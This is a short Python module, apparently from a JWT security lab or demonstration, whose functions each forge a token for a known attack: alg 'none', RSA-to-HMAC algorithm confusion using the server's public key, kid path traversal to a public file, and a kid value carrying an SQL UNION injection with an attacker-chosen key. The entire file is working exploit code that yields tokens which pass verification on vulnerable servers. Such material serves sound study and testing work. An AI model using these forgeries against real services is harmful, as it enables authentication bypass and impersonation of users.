"""Forged tokens, one function per attack. Every forgery uses only public information.

Author: Animesh Kumar Dubey
"""

from __future__ import annotations

import hashlib
import hmac

from .tokens import b64e, segment


def _hs256(header: dict, claims: dict, secret: bytes) -> str:
    signing_input = f"{segment(header)}.{segment(claims)}"
    sig = hmac.new(secret, signing_input.encode(), hashlib.sha256).digest()
    return f"{signing_input}.{b64e(sig)}"


def alg_none(claims: dict) -> str:
    """No signature at all: ``{"alg": "none"}`` and an empty third segment."""
    return f"{segment({'alg': 'none', 'typ': 'JWT'})}.{segment(claims)}."


def alg_confusion(public_pem: bytes, claims: dict, kid: str = "rsa-1") -> str:
    """HS256 signed with the server's RSA *public* key (downloaded from it) as the HMAC secret."""
    return _hs256({"alg": "HS256", "typ": "JWT", "kid": kid}, claims, public_pem)


def kid_path_traversal(public_file_bytes: bytes, claims: dict, path: str = "../public/robots.txt") -> str:
    """kid points at a public file; its bytes (anyone can fetch them) become the HMAC secret."""
    return _hs256({"alg": "HS256", "typ": "JWT", "kid": path}, claims, public_file_bytes)


def kid_sql_injection(claims: dict, chosen_key: bytes = b"attacker-key") -> str:
    """kid closes the SQL string and UNIONs in a key the attacker chose."""
    kid = f"nope' UNION SELECT '{chosen_key.decode()}"
    return _hs256({"alg": "HS256", "typ": "JWT", "kid": kid}, claims, chosen_key)
